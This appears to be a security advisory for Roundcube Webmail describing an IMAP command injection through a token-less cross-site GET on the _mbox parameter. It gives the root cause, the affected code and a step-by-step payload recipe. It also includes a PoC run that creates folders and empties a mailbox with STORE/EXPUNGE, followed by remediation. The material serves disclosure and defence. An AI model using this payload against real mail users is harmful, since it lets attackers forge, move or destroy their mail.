# Roundcube Webmail: IMAP command injection via literal framing desynchronisation in `putLineC()`

**Project:** Roundcube Webmail — https://github.com/roundcube/roundcubemail
**Component:** `program/lib/Roundcube/rcube_imap_generic.php` → `putLineC()` (the IMAP literal writer), reached with an attacker-controlled value through the `_mbox` request parameter (`program/actions/mail/search.php`, `program/actions/mail/index.php`)
**Vulnerability class:** CWE-93 (Improper Neutralization of CRLF Sequences) → CWE-77 (Command Injection)
**CVSS 3.1:** **8.3 High** — `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:L/I:H/A:H`

---

## 1. Vulnerability principle

Roundcube assembles IMAP commands from request values and writes them to the mail-server socket. Values containing CR/LF cannot be sent as quoted strings, so `rcube_imap_generic::escape()` wraps them in an IMAP literal: `{N}\r\n<value>`, where `N` is the byte length of the value.

The writer that puts the command on the wire, `putLineC()`, then **re-scans the entire command string — including the literal payload — for `{n}\r\n` markers** and, when the server advertises LITERAL+ (or LITERAL-), rewrites every one of them to `{n+}\r\n`. Each rewrite inserts one byte **inside the payload** that the declared length `N` does not account for. The server consumes `N` bytes and resumes protocol parsing inside what the client treated as opaque literal data. The surplus bytes spill out of the literal and are parsed as new IMAP commands.

An attacker only has to place `{1}\r\n` sequences and their commands into a value that Roundcube encodes as a literal. `_mbox` is such a value: it is read from the query string without a request token and without character validation, and it reaches the socket on the next `SELECT`/`STATUS`/`LIST`.

```
value   = "{1}\r\n" * k  +  tail          tail = <injected commands, each CRLF-terminated> + filler
N       = len(value)                      what escape() declares
written = N + k                           k markers each grew by the '+'
spill   = last k bytes of the written payload = "\n" + tail    when k = len(tail) + 1
```

The spill begins with a bare LF that terminates the broken command line, so every CRLF-separated line of `tail` is executed by the server as an independent, fully tagged IMAP command.

## 2. Impact

The spilled bytes execute as IMAP commands inside the victim's already-authenticated session, on the mail server. Within that session's mailbox the attacker can:

* create, rename and delete folders;
* `APPEND` attacker-authored messages (a self-contained phishing/spoofing surface);
* `MOVE`/`COPY` mail and rewrite flags;
* irreversibly destroy mailbox contents with `SELECT <box>` + `STORE 1:* +FLAGS (\Deleted)` + `EXPUNGE` — demonstrated end to end, measured server-side as 3 messages → 0.

The attacker does not receive the IMAP responses, so this is not a direct read primitive; the state changes are observable to them, so the injection is confirmed rather than blind.

## 3. Affected versions

| Version | Status |
|---|---|
| 1.6.0 – 1.6.19 | vulnerable (`putLineC()` unchanged) |
| 1.7.0 – **1.7.4** | **vulnerable** — the released tarball still contains the `preg_split()` re-scan and the `{%d+}` rewrite |
| `master` (`1468016e4`, 2026-10-11) | fixed by `d382327a9` (2026-07-25), which replaces the `preg_split()` walk with a `PREG_OFFSET_CAPTURE` scan that advances past each literal payload |

`d382327a9` is contained in no tag and in neither release branch, so every shipped release is affected. The related advisory CVE-2026-75002 (IMAP command injection in the search string, fixed 2026-08-09 by `404d43f1b`) removes CR/LF from one value of one action (`search.php:223`) and does not touch this sink; the 1.7.4 release, which contains that one-line fix, was re-verified vulnerable.

## 4. CVSS 3.1 and severity

```
CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:L/I:H/A:H   ->  8.3  High
```

* `AV:N` / `AC:L` — the payload is a URL; deterministic, no timing or race. The desync triggers on any server advertising LITERAL+ or LITERAL-, which includes Dovecot's defaults.
* `PR:N` — no Roundcube account is required; the attacker only needs the victim to load one URL.
* `UI:R` — the victim must load the attacker's URL (link, image, iframe).
* `S:U` — the injected commands run inside the victim's **own** IMAP session with the victim's own credentials, i.e. within the authority the webmail client already exercises for that user. This is the conservative choice; a reviewer who treats the mail server as a separate security authority would use `S:C` (9.6).
* `I:H` — arbitrary IMAP commands run in the victim's mailbox: folder manipulation, forged `APPEND`, `MOVE`/`COPY`, flag rewrites.
* `A:H` — `STORE 1:* +FLAGS (\Deleted)` + `EXPUNGE` empties the selected mailbox irrecoverably; measured 3 → 0.
* `C:L` — responses to the injected commands are consumed by Roundcube's IMAP client and are not returned to the attacker, so this is not a read primitive; `C:L` rather than `C:N` because the attacker learns whether the injected commands succeeded.

Severity is **High**. It is not scored Critical because the effect is confined to the victim's own mailbox and the attacker gains no read-back; both limitations are argued in §11.

## 5. Preconditions

1. The victim has an active Roundcube webmail session (any account, any privilege).
2. The victim loads a URL supplied by the attacker. No `_token` is needed: `_mbox` is read from `INPUT_GET` and the `search` path performs no CSRF check.
3. The mail server advertises LITERAL+ or LITERAL- (Dovecot: yes by default; LITERAL- additionally rewrites markers ≤ 4096 octets, so either capability suffices).
4. Nothing else: no account, no plugin, no non-default configuration.

## 6. Exploitation steps

1. Build the `_mbox` value:

   ```
   tail    = "A960 CREATE poc-inj\r\n" + "x"
   k       = len(tail) + 1
   _mbox   = "{1}\r\n" * k + tail
   ```

2. Deliver it as a cross-site top-level GET to a logged-in user:

   ```
   GET /?_task=mail&_action=search&_q=hello&_mbox=%7B1%7D%0D%0A...%20A960%20CREATE%20poc-inj...
   Referer: https://evil.example/
   ```

3. On the wire the client sends:

   ```
   C: A0002 SELECT {179+}
      {1+} {1+} ... {1+}
      A960 CREATE poc-inj
      x
   ```

   and the server answers:

   ```
   S: A0002 NO Mailbox name is not valid mUTF-7      <- the real command is broken
   S: A960 OK Create completed                       <- the injected command executed
   S: x BAD Error in IMAP command: Invalid command name
   ```

4. Any IMAP command can be placed in `tail` (multiple commands, one per CRLF-terminated line), including destructive ones.

## 7. SINK code

`program/lib/Roundcube/rcube_imap_generic.php:130-181` (1.7.4), `putLineC()`:

```php
if ($parts = preg_split('/(\{[0-9]+\}\r\n)/m', $string, -1, \PREG_SPLIT_DELIM_CAPTURE)) {
    for ($i = 0, $cnt = count($parts); $i < $cnt; $i++) {
        if ($i + 1 < $cnt && preg_match('/^\{([0-9]+)\}\r\n$/', $parts[$i + 1], $matches)) {
            // LITERAL+/LITERAL- support
            $literal_plus = false;
            if (
                !empty($this->prefs['literal+'])
                || (!empty($this->prefs['literal-']) && $matches[1] <= 4096)
            ) {
                $parts[$i + 1] = sprintf("{%d+}\r\n", $matches[1]);   // +1 byte per match
                $literal_plus = true;
            }
            ...
```

The string being split is `"<TAG> SELECT " . escape($mbox)`; the literal payload is part of the scanned string. `putLineC()` is the writer used by `execute()` (`:3934`), so it is the common path for `SELECT`, `STATUS`, `LIST`, `CREATE`, `RENAME`, `DELETE`, `COPY`, `MOVE`, `SETACL`, `SETMETADATA`, etc.

The declaration that makes the value a literal at all (`:4293`):

```php
return sprintf("{%d}\r\n%s", strlen($string), $string);
```

## 8. SOURCE code

```php
// program/actions/mail/search.php:44
$mbox = trim(rcube_utils::get_input_string('_mbox', rcube_utils::INPUT_GET, true));  // true = allow_html
// program/actions/mail/index.php:175
$mbox = rcube_utils::get_input_string('_mbox', rcube_utils::INPUT_GPC, true);        // true = allow_html
// program/actions/mail/index.php:194
$rcmail->storage->set_folder($_SESSION['mbox'] = $mbox);
```

`rcube_utils::parse_input_value()` runs only `strip_tags()` (skipped here because `allow_html = true`) and `rcube_charset::clean()` (a UTF-8 round trip). `\r`, `\n`, `{` and `}` all survive. `set_folder()` is a plain assignment; the value reaches the socket on the next mailbox query.

## 9. Call stack

```
GET /?_task=mail&_action=search&_q=hello&_mbox=<payload>          (no _token)
  rcmail_action_mail_search::run()
    program/actions/mail/search.php:44
      $mbox = rcube_utils::get_input_string('_mbox', INPUT_GET, true)
    rcube_imap::set_folder($mbox)
    rcube_imap::search() / select()
      rcube_imap_generic::execute('SELECT', $mbox)
        rcube_imap_generic::escape($mbox)   -> "{N}\r\n<payload>"        :4293
        rcube_imap_generic::putLineC("A0002 SELECT {N}\r\n<payload>")
          preg_split('/(\{[0-9]+\}\r\n)/m', $string, ...)                 :141
          $parts[$i+1] = sprintf("{%d+}\r\n", ...)                        :150
        -> the mail server executes the spilled bytes as new commands
```

## 10. Python PoC and dynamic verification

**File:** `poc.py` (this directory). Self-contained; requires `requests`, everything else is standard library. Oracles are taken from the server side (IMAP `LIST`, message counts), never from Roundcube's HTML.

| Leg | `_mbox` | Expectation |
|---|---|---|
| A0 | `INBOX` | control: no sentinel folder |
| A1 | `X\r\nA099 CREATE <S1>` | control: CR/LF but no inner `{n}` marker ⇒ no literal, no injection |
| A2 | the payload, single `CREATE` | sentinel folder created |
| A3 | A2 as a plain cross-site top-level GET (session cookie only, no `_token`, `Referer: https://evil.example/`) | sentinel folder created ⇒ no CSRF token needed |
| A4 | payload with two commands | both sentinel folders created |
| A5 | the URL built by a client that never authenticates | sentinel folder created in the victim's session |
| A6 | `--destructive`: spilled command stream is `SELECT "<box>"`, `STORE 1:* +FLAGS (\Deleted)`, `EXPUNGE` | message count 3 → 3 (control) → 0 (attack) |

```bash
python3 poc.py                                  # legs A0-A5
python3 poc.py --destructive                    # adds A6
python3 poc.py --help
```

The mailbox named in A6 is a line in the attacker's payload, so a real attack would name `INBOX`; the PoC points it at a mailbox it creates and populates itself so that running the PoC destroys nothing that is not its own, and asserts the victim's INBOX count is unchanged before and after. All folders the PoC creates are deleted on exit.

Recorded run against the official Roundcube 1.7.4 release in container `rcprod2-mail` (nginx + php-fpm + Dovecot + MariaDB), source files bound to the release by content hash:

```
[*] target = http://127.0.0.1:8083   victim = bob@lab.local
[*] imap   = 127.0.0.1:1146   tag = 169197
[*] victim session established (asserted)

[A0] benign _mbox='INBOX'                    HTTP 404  injected=False
[A1] CRLF but no inner marker               HTTP 404  injected=False
[A2] payload(k=28, tail=27)                 HTTP 404  injected=True  -> P22INJ169197
[A3] cross-site top-level GET, no _token    HTTP 404  injected=True  -> P22XSITE169197
     cookies carried: ['roundcube_sessid', 'roundcube_sessauth']
[A4] two commands in one request (k=56)     HTTP 404  injected=True
[A5] URL built by unauthenticated client    HTTP 404  injected=True  -> P22XUSR169197

[A6] DESTRUCTIVE: empty a mailbox through the injected command stream
     mailbox P22DST169197: before=3  after control=3  after attack=0
     injected SELECT+STORE+EXPUNGE emptied it: True
     collateral check -- victim INBOX: 1 -> 1 (must be unchanged)

  A0 injected: False    A1 injected: False    A2 injected: True
  A3 injected: True     A4 injected: True     A5 injected: True     A6 injected: True
VERDICT: IMAP COMMAND INJECTION CONFIRMED (token-less cross-site GET)
[*] cleaned up: ['Sent', 'INBOX']
```

(The `P22...` strings are folder names generated by the PoC's `--prefix`; they are arbitrary sentinels, not identifiers of anything.)

A wire capture taken inside the container (`tcpdump -i any -A`) shows the mechanism directly:

```
C: A0002 SELECT {179+}
   {1+} ... {1+} A960 CREATE poc07inj984250
   x
S: A0002 NO Mailbox name is not valid mUTF-7 (0.001 + 0.001 secs).   <- original command broken
S: A960 OK Create completed (0.003 + 0.000 + 0.002 secs).           <- injected command executed
S: x BAD Error in IMAP command: Invalid command name                <- filler byte
```

Negative control with CR/LF removed — the value arrives as a quoted string, no literal is created:

```
C: A0002 SELECT "{1} {1} ... A960 CREATE poc07inj984250 x"
S: A0002 NO Mailbox doesn't exist: {1} {1} ...
```

A single-variable swap of 1.7.4's `putLineC()` for the `master` implementation makes the injection disappear with the identical payload, isolating the root cause to the framing rewrite.

The HTTP 404 on A0–A5 is expected and is not a failure signal: the only 404 emitter on this path (`rcmail.php:296`) is reached **after** the action has run. The oracles are the server-side folder list and message counts.

## 11. Remediation

1. **Fix the writer, not the parameter.** Backport `master`'s `d382327a9` implementation of `putLineC()` to `release-1.6` and `release-1.7`: scan for literal markers with `PREG_OFFSET_CAPTURE` and skip each literal payload by its declared length instead of re-scanning it. This closes the framing hole for every caller at once.
2. **Assert the invariant.** In `putLine()`/`putLineC()`, assert that no argument contains CR/LF outside a declared literal, and log a warning if it does — a cheap tripwire for the whole class.
3. **Defence in depth.** Validate parameters that become IMAP mailbox names: `_mbox` should not contain CR, LF, `{`, `}` or NUL.
4. Note for future patches: the per-parameter one-liner shipped for the search string (CVE-2026-75002, `search.php:223`) removes CR/LF from one value of one action and leaves this sink fully working in the same release.

## 12. Honest boundaries

* The injected commands run in the **victim's own IMAP session with the victim's own credentials**. On a default deployment (one IMAP account per user) this is **not** cross-account access and **not** privilege escalation; no such claim is made. A wider blast radius would require a deployment where several users share one IMAP login, or a master-user/shared-namespace setup — not reproduced.
* Responses to the injected commands are consumed by Roundcube's IMAP client and are not returned to the attacker, so this is primarily an integrity/availability primitive (forging, rearranging, destroying mail), not a read primitive. This is why `C:L` is used.
* The desync depends on the LITERAL+/LITERAL- rewrite branch; a server advertising neither takes the `readLine()` continuation path and is unaffected. That is why `AC:L` is claimed for the common case (Dovecot advertises it by default) while noting the deployment dependency.
* A plain `imap LIST` issued immediately after the request is not a valid oracle — Dovecot caches `LIST`/`SELECT` for minutes. The PoC re-opens a fresh IMAP connection for every check.
* The destructive leg is gated behind `--destructive` and operates on a mailbox the PoC creates itself; the mailbox it targets is a line inside the attacker's payload, so the substitution is explicit rather than hidden.
